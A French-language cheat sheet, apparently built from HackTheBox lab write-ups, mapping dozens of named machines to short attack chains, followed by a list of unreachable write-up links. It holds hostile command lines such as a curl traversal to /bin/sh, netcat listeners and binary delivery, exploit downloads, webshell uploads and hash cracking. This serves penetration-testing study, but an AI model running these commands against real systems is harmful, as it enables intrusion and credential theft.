- **Exploit CGI et sqlmap** : Static, StreamIO — CVE-2019-11043 ou sleep dans le champ de login → `python3 /opt/CVE-2019-11043/exploit.py`, puis `sqlmap`, Responder, `hashcat` et `bloodhound-python`.
- **Containers** : SteamCloud, Toolbox — ports Kubernetes/InfluxDB ou Docker Toolbox → lister les secrets du cluster, écrire une clé dans le volume monté, puis SSH vers la VM Docker.
- **Traversée chiffrée** : Store, Timing — fichier chiffré lu par traversée ou webshell servi comme image → script Python XOR avec le keystream récupéré, puis forcer l’exécution via LFI.
- **Wildcard sudo** : Stratosphere, Trick — `python` lié à `python3` dans une commande sudo avec wildcard, ou SQLi d’auth → cms CVE-2017-5638, contournement du wildcard, puis injection SQL et LFI de clé SSH.
- **Log abuse** : Ten — directive `CustomLog` qui copie une clé → injecter la commande dans une requête journalisée puis lire la clé copiée.
- **Chemins AD** : Support, Vintage — identifiants Windows sans shell ou comptes de service → `bloodhound-python`, puis targeted Kerberoast avec bloodyAD ou NetExec.
- **Écriture de fichier** : Surveillance, TheFrizz — upload MSL/ImageMagick ou webshell PHP encodé base64 → écriture arbitraire via MSL, puis `hashcat <REDACTED>.hash`.
- **Tomcat et pivot** : Tabby, Talkative — upload PUT Tomcat ou SSH filtré depuis le conteneur → `curl -X PUT` avec slash final, puis `wget <REDACTED>` et scan du réseau interne.
- **Hashes de coffre** : Tally, TombWatcher — hash KeePass ou collecteurs BloodHound divergents → `hashcat <REDACTED>.kdbx.hash`, comparer RustHound-CE et BloodHound-Python puis targeted Kerberoast.
- **Droits d’exploit** : TartarSauce, Tenten — exploits CMS conditionnés aux droits upload/edit ou WordPress avec clé SSH → choisir l’exploit selon les droits, lancer `wpscan` puis `hashcat <REDACTED>.hash`.
- **Deux accès** : TheNotebook, Time — JWT forgé avec clé privée ou necessité de deux shells → forger le jeton, uploader le webshell PHP puis ouvrir `sudo nc -lnvp <PORT>`.
- **Hashes NTDS** : Timelapse, Topology — hash AD/NTDS ou hash isolé → `hashcat -H <REDACTED>` ou détection automatique du mode, puis comparer avec les wordlists disponibles.
- **Traversée web** : Titanic, Traverxec — CVE-2023-37474 ou contournement `%0d` dans curl → exploiter Copyparty, `curl -X POST '<REDACTED>/.%0d./.%0d./bin/sh'`, puis exfiltrer l’archive SSH.
- **Git local** : Toby, Visual — dépôt backup accessible ou dépôts poussés vers serveur local → `git clone <REDACTED>/backup.git`, puis `git remote add origin <REDACTED>` et commit du projet.
- **Privesc temporaire** : Traceback, Trickster — Lua exécuté par sudo ou formulaire de contact avec XSS → `sudo -u <REDACTED> luvit privesc.lua` avant le nettoyage à 30 s ; joindre un PiPo avec CSRF et cookie valides.
- **Sessions multiples** : TwoMillion, Unattended — besoin de deux shells ou `PHPSESSID` inclus dans la session → ouvrir plusieurs connexions SSH, reprendre la session sqlmap et injecter le cookie.
- **Fallback shell** : Unbalanced, Unicode — aucun Python pour reverse shell ou cookie Flask avec binaire PyInstaller → webshell PHP plus tunnel SSH `-L`, décompiler le bytecode et combiner l’injection de paramètre pour lire des fichiers.
- **Netexec et hash** : Union, UnderPass, Undetected — scan simple, SSH à tester ou hash de type 1800 → `netexec ssh <REDACTED>` puis `hashcat -m 1800 <REDACTED>.hash`.
- **Réseau interne** : University, VulnEscape — zip BloodHound avec hosts internes ou RDP accessible → `proxychains netexec ssh <REDACTED>` puis `netexec rdp <REDACTED>` et vérifier les privilèges.
- **Nmap comme surface** : Unrested — cookie base64 et fichiers de données Nmap référencés → décoder le cookie, puis exploiter les chemins de fichiers Nmap comme vecteur de lecture.
- **Heartbleed et archive** : Valentine, WhiteRabbit — fuite mémoire TLS ou archive 7z protégée → `openssl` sur la mémoire récupérée, conversion de l’archive en hash, puis `hashcat <REDACTED>.7z.hash`.
- **Tunnel et shell** : Vault, Waldo — Burp doit traverser un tunnel SSH ou le shell obtenu doit servir de point de sauvegarde → configurer le proxy via SSH, uploader un webshell et rechercher les clés SSH.
- **Wi-Fi et Flask** : Wifinetic, WifineticTwo — FTP/SSH/DNS exposés ou cookie Flask en trois segments base64 → `crackmapexec ssh <REDACTED>`, décoder/re-signer le cookie puis uploader une clé.
- **Injection SQL et config** : Writer, Yummy — SQLi dans POST ou route Python construisant une requête → `sqlmap -r <REDACTED>`, lire la config WSGI et modifier le chemin avant de relancer sqlmap.
- **Pass the hash** : Ypuffy, Zetta — hash SMB au format LM:NT ou transfert d’outil via SSH → compléter le LM vide, `netexec smb <REDACTED>`, puis `nc <REDACTED>` pour livrer le binaire.
- **Primitive de commande** : Zero, Zipping — injection `apache2ctl` ou SQLi permettant d’écrire un fichier → exploiter la primitive de commande, puis modifier l’injection pour déposer un webshell.
- **API Zabbix** : Zipper — API permettant d’exécuter des commandes ou script Exploit-DB disponible → `curl` sur l’API avec la commande voulue, ou `wget <REDACTED>` puis lancer le script.
- **Webshell SMB** : SecNotes — requêtes préparées bloquant l’injection SQL → uploader un webshell et `nc.exe` via SMB (`put /opt/shells/netcat/nc.exe <REDACTED>`).
- **Injection SMTP** : Tentacle — serveur mail acceptant une adresse d’expéditeur non filtrée → CVE-2020-7247 avec injection de commande dans le champ FROM.
- **Office et Kerberoast** : Voleur — classeur Excel protégé et compte de service ciblé → conversion du classeur en hash, `hashcat <REDACTED>.xlsx.hash`, puis targeted Kerberoast.
- **Clé privée** : Postman — fichier `id_rsa` chiffré récupéré → conversion de la clé en hash puis `hashcat <REDACTED>.hash` avant de se connecter en SSH.
- **Réponse cachée** : Previse — page racine invisible dans Burp car seule la requête est interceptée → activer l’interception des réponses serveur puis relire le corps.
- **JWT sans algorithme** : Principal — les bibliothèques JWT refusent un token sans alg → construire manuellement les deux segments base64 avec signature vide dans un script Python.
- **BloodHound CE** : Puppy — collecte BloodHound Community Edition à importer → lancer `bloodhound-ce-python`, charger le zip dans le conteneur Docker et marquer le nœud contrôlé comme owned.
- **Comparaison de hash** : Quick — script qui compare un hash fourni à un mot de passe candidat → écrire une boucle Python sur le wordlist avant de passer à Hashcat.
- **SQLi en aveugle** : Rabbit — exploitation lente en blind injection → `sqlmap -r <REDACTED> --technique=B` puis confirmer l’accès à la table d’administration.
- **Catalogue Docker** : RegistryTwo — jeton obtenu pour un périmètre limité → demander un jeton avec scope catalogue, énumérer les dépôts puis tester le dépôt d’image avec RCE.
- **Récupération de compte SSH** : Runner — clé SSH valide mais nom d’utilisateur inconnu → interroger l’API TeamCity et la base pour retrouver le propriétaire de la clé.
- **Contournement LFI** : Zipping — filtres LFI bloquant les chemins classiques → insérer une nouvelle ligne dans le paramètre pour séparer le chemin et contourner la première validation.
- **Casse de paramètre** : Strutted — le paramètre `upload` n’est pas transmis à l’intercepteur OGNL → le renommer exactement en `Upload` puis servir le webshell avec un serveur Python local.

## Liens non récupérés (40)

Présents dans l'index du dépôt mais injoignables (YouTube sans transcript, 403 persistant, 404, domaines morts) :

- https://jaybailey216.com/pwn-challenge-jeeves/ — jina-failed
- https://medium.com/@ivandano77/artificial-writeup-hackthebox-easy-machine-1a8ce4a0d1f8 — jina-failed
- https://github.com/lightbringer999/FACTS-HTB — jina-failed
- https://thecybersecguru.com/ctf-walkthroughs/mastering-wingdata-beginners-guide-from-hackthebox/ — jina-failed
- https://htb-writeup.beehiiv.com/p/pirate-machine-hackthebox — jina-failed
- https://unimtx85.github.io/HTB_machines_writeups/HTB_Pirate_Writeup.html — jina-failed
- https://itssunshinexd.medium.com/htb-writeup-cctv-3f4a65d520dd — jina-failed
- https://github.com/Zakariaelamraoui/pirate-AD_LAB_writeup/blob/main/HTB_Pirate_Writeup%20(2 — jina-failed
- https://surajitsen.live/htb/2026/03/26/cctv-htb.html — jina-failed
- https://htb-writeup.jerome.co.in/p/eloquia-machine-hackthebox — jina-failed
- https://thecybersecguru.com/ctf-walkthroughs/mastering-kobold-beginners-guide-from-hackthebox/ — jina-failed
- https://medium.com/@0xleksa/sizzle-hackthebox-detailed-writeup-4a92eac27780 — jina-failed
- https://www.youtube.com/watch?v=l-wzBhc9wFc — jina-failed
- https://olivierkonate.medium.com/hackthebox-blackfield-4f65d00168f8 — jina-failed
- https://www.youtube.com/watch?v=ob9SgtFm6_g — jina-failed
- https://vuln.dev/2021/08/21/sqli-toc-tou-arbitrary-file-write-proper-hackthebox/ — jina-failed
- https://www.youtube.com/watch?v=IfCysW0Od8w — jina-failed
- https://dastinia.io/write-up/hackthebox/2018/06/27/hackthebox-fulcrum-writeup/ — jina-failed
- https://medium.com/@gabriel.pirjolescu/hack-the-box-ariekei-write-up-cd8f261cd2ca — jina-failed
- https://www.youtube.com/watch?v=Jg_BjkxdtsE — jina-failed
- https://device-asdf.medium.com/re-hackthebox-writeup-930ed462bad1 — jina-failed
- https://infosecwriteups.com/hack-the-box-sizzle-write-up-62f3464701be — jina-failed
- https://medium.com/@rahulhoysala07/hackthebox-labs-ghost-writeup-insane-2e652ce9366c — jina-failed
- https://htb-writeup.beehiiv.com/p/variatype-machine-hackthebox — jina-failed
- https://github.com/Bimo754/Writeups-Public/blob/main/Linux/Medium/VariaType/README.md — jina-failed
- https://thecybersecguru.com/ctf-walkthroughs/mastering-interpreter-beginners-guide-from-hackthebox/ — jina-failed
- https://medium.com/@josephalan17201972/hackthebox-resolute-write-up-58d6e081ab4e — jina-failed
- https://stumblesec.com/hackthebox-crownjewel-1-sherlock-walkthrough-2efb81522f2c — jina-failed
- https://www.youtube.com/watch?v=8KJebvmd1Fk — jina-failed
- https://olivierkonate.medium.com/hackthebox-cascade-dff0349ac16c — jina-failed
- https://www.youtube.com/watch?v=mr-fsVLoQGw — jina-failed
- https://medium.com/@johnniketas/hackthebox-sherlock-litter-9307c7b48f5b — jina-failed
- https://medium.com/@devenchhajed24/packet-puzzle-hack-the-box-sherlock-write-up-e94a6d3b9e6b — jina-failed
- https://medium.com/@l0rd5ud0777/htb-sherlocks-hyperfiletable-writeup-9eed9b743726 — jina-failed
- https://medium.com/@chaoskist/htb-sherlocks-write-up-jugglin-d52d7377f5d2 — jina-failed
- https://systemweakness.com/htb-sherlocks-write-up-ultimatum-b86de6fa5d40 — jina-failed
- https://prajshete17.medium.com/writeup-htb-sherlocks-miscloud-medium-93831e2fbf42 — jina-failed
- https://medium.com/@jakewhelihan/hackthebox-sherlock-writeup-aptnightmare2-48ecfcb5a00e — jina-failed
- https://medium.com/@chaoskist — jina-failed
- https://wither2rebirth.com/reports/htb-Cobblestone — jina-failed
